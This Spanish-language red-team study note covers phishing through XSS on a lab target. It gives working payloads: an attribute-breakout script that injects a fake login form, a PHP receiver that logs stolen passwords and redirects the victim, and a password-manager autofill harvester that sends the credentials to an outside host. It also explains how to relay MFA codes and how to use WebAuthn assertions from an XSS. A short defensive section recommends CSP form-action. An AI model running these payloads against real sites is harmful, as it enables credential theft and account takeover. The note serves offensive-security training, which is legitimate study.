---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "Inyectar un formulario falso en el dominio legítimo elimina todas las señales que delatan un phishing — y abre el abuso del gestor de contraseñas y el relay de MFA"
Fecha de actualización: 2026-12-11
Nota previa: "[[09 - Defacing]]"
Nota siguiente: "[[11 - Robo de sesión]]"
Area: "[[XSS.base|XSS]]"
---
<mark style="background: #ADCCFFA6;">El phishing vía XSS inyecta un formulario de credenciales en una página legítima para que la víctima lo rellene creyendo que es el sitio real</mark>. Lo que lo hace distinto —y mucho más efectivo— de cualquier phishing por correo es que no hay nada falso que detectar.

# Por qué este phishing derrota el entrenamiento del usuario

Todo lo que se enseña a un usuario para identificar un phishing se basa en señales externas al contenido: mira el dominio, mira el candado, desconfía de los enlaces raros. <mark style="background: #FFB86CA6;">Con un XSS, **todas** esas señales son legítimas</mark>:

| Señal que el usuario comprueba | Qué ve |
| - | - |
| Dominio en la barra | El dominio real de la empresa |
| Certificado TLS / candado | Válido, emitido para ese dominio |
| Ruta de la URL | Una ruta real de la aplicación |
| Aspecto de la página | El sitio auténtico, porque *es* el sitio auténtico |

<mark style="background: #8000E1A6;">No queda ninguna pista observable</mark>. Es la razón por la que un XSS en una aplicación de confianza vale, desde el punto de vista de la ingeniería social, muchísimo más que un dominio parecido bien montado.

# Romper el contexto e inyectar el formulario

El escenario: un visor de imágenes en `/phishing` con un parámetro `url=` cuyo valor acaba dentro del `src` de un `<img>`. Un `<script>` directo no ejecuta —cae dentro de un atributo—, así que primero hay que [[04 - Contextos de inyección y el parser HTML|escapar del contexto]]:

```html
'><script>alert(window.origin)</script>
```

Con ejecución confirmada, se escribe el formulario. El `action` apunta a tu servidor:

```javascript
document.write('<h3>Please login to continue</h3>\
<form action="https://x.yz/collect">\
<input name="username" placeholder="Username" autocomplete="username">\
<input type="password" name="password" placeholder="Password" autocomplete="current-password">\
<input type="submit" value="Login"></form>');
```

El formulario original sigue visible y delata el engaño, así que se elimina por su `id` (localizable con el inspector) y se comenta el HTML sobrante tras el payload:

```javascript
document.getElementById('urlform').remove();
```

El payload completo sobre el parámetro reflejado:

```html
'><script>document.write('...formulario...');document.getElementById('urlform').remove();</script><!--
```

# Recoger las credenciales sin levantar sospechas

Un `nc -lvnp 80` recibe los datos, pero la víctima acabaría en una página de error — señal de alarma inmediata. Un receptor que **registre y redirija** mantiene la ilusión de que el login funcionó:

```php
<?php
if (isset($_GET['username']) && isset($_GET['password'])) {
    $file = fopen("creds.txt", "a+");
    fputs($file, date('c') . " | {$_GET['username']} | {$_GET['password']}\n");
    fclose($file);
    header("Location: https://target.htb/phishing/index.php");
    exit();
}
?>
```

<mark style="background: #FFB8EBA6;">La redirección es la pieza que hace el ataque creíble</mark>: la víctima vuelve a la página real, probablemente ya autenticada por su sesión existente, y concluye que el login fue correcto.

# Abusar del gestor de contraseñas

Esta es la variante que el material clásico no cubre y que cambia la economía del ataque. <mark style="background: #ADCCFFA6;">Los gestores de contraseñas —el del navegador y los de terceros— rellenan automáticamente los formularios que coinciden con el **origen** guardado</mark>. Y un XSS está, por definición, en ese origen.

El ataque no necesita engañar a nadie: inyecta un formulario de login con los atributos `autocomplete` correctos, deja que el gestor lo rellene y lee los valores con JavaScript.

```javascript
const f = document.createElement('form');
f.innerHTML = '<input name="username" autocomplete="username">' +
              '<input type="password" name="password" autocomplete="current-password">';
document.body.appendChild(f);
setTimeout(() => {
  fetch('https://x.yz/c?u=' + encodeURIComponent(f.username.value) +
        '&p=' + encodeURIComponent(f.password.value));
}, 1500);
```

> [!warning]+ Los navegadores han puesto fricción, no han cerrado la puerta
> No es el ataque de 2015. Los navegadores y gestores actuales añadieron mitigaciones: <mark style="background: #FFB8EBA6;">exigir un **gesto del usuario** antes de rellenar, no rellenar campos invisibles o de tamaño cero, y en algunos casos requerir que el formulario esté sobre HTTPS y visible</mark>. La consecuencia práctica es que el formulario tiene que ser real y visible, y que suele hacer falta que la víctima interactúe con la página (un clic en cualquier sitio basta a menudo). <mark style="background: #FF5582A6;">Sigue funcionando en muchas combinaciones de navegador y gestor</mark>, y cuando funciona es devastador: obtienes las credenciales sin que la víctima escriba nada ni sospeche nada. Pruébalo contra el navegador objetivo antes de darlo por válido o por inútil.

# El límite: MFA, y por qué FIDO2 tampoco es magia aquí

Robar usuario y contraseña ya no suele bastar: hay un segundo factor. Dos escenarios muy distintos:

**MFA por OTP (TOTP, SMS).** Es phishable. El formulario inyectado puede pedir el código y tu receptor hacer de **proxy inverso** —la técnica de `evilginx2` / `modlishka`—: reenvía credenciales y OTP al login real en tiempo real, captura la cookie de sesión que devuelve el servidor y te la queda. La víctima entra correctamente y tú te quedas con una sesión válida. <mark style="background: #FFB86CA6;">El XSS *in-domain* elimina la única señal que delataría ese proxy: el dominio sospechoso</mark>.

**MFA resistente al phishing (FIDO2/WebAuthn, passkeys).** Aquí hay un matiz que conviene entender bien porque se explica mal casi siempre. WebAuthn está **ligado al origen**: el navegador firma una aserción que incluye el origen que la pidió, de modo que un atacante en `evil.com` no puede reutilizarla contra `banco.com`. Eso mata el phishing remoto.

> [!important]+ Pero un XSS **está** en el origen
> <mark style="background: #FF5582A6;">Un XSS puede invocar `navigator.credentials.get()` desde el origen legítimo y obtener una aserción perfectamente válida para ese origen</mark>, así que FIDO2 no protege contra XSS del mismo modo que protege contra phishing. Lo que sí hace es limitar el daño: <mark style="background: #8000E1A6;">la aserción es de un solo uso y ligada a un *challenge*, y la clave privada no sale nunca del autenticador</mark> — no puedes exportar una credencial reutilizable ni autenticarte después desde tu máquina. El ataque viable es usar la aserción **en el momento**, dentro del navegador de la víctima, que es precisamente el modelo de [[00 - Introducción a la explotación XSS avanzada|explotación avanzada]]: no robas la sesión, la usas.
>
> Conclusión operativa para el informe: *"la organización usa passkeys"* no reduce la severidad de un XSS tanto como suelen argumentar. Reduce la persistencia del acceso, no la capacidad de actuar.

# Instrumental y detección

- **`BeEF`** (Browser Exploitation Framework) automatiza el *hooking* del navegador y trae módulos de ingeniería social listos (formularios falsos, falsas notificaciones de actualización, falsos prompts de HTTP Basic). Es potente para demos de impacto en un red team; en bug bounty resulta pesado y su `hook.js` está muy detectado.
- **Detección**, lado defensivo: un formulario inyectado que apunta a un dominio externo viola `form-action` de la [[04 - Content Security Policy (CSP)|CSP]] y genera un informe de violación — una de las señales más limpias que existen (ver [[12 - Detección y telemetría de XSS]]). <mark style="background: #ADCCFFA6;">`form-action 'self'` es una directiva muy poco usada y que corta este ataque de raíz</mark>.

Inyectar formularios roba credenciales, pero hay un atajo que no las necesita: quedarse directamente con la sesión ya iniciada. Eso es [[11 - Robo de sesión]].

> [!info]+ Fuentes de referencia
> - [W3C — Web Authentication (WebAuthn) Level 2](https://www.w3.org/TR/webauthn-2/) — el *origin binding* y el modelo de aserciones.
> - [MDN — `form-action`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/form-action) — la mitigación directa.
> - [evilginx2](https://github.com/kgretzky/evilginx2) — proxy AiTM de referencia para derrotar OTP.
> - [BeEF](https://github.com/beefproject/beef)
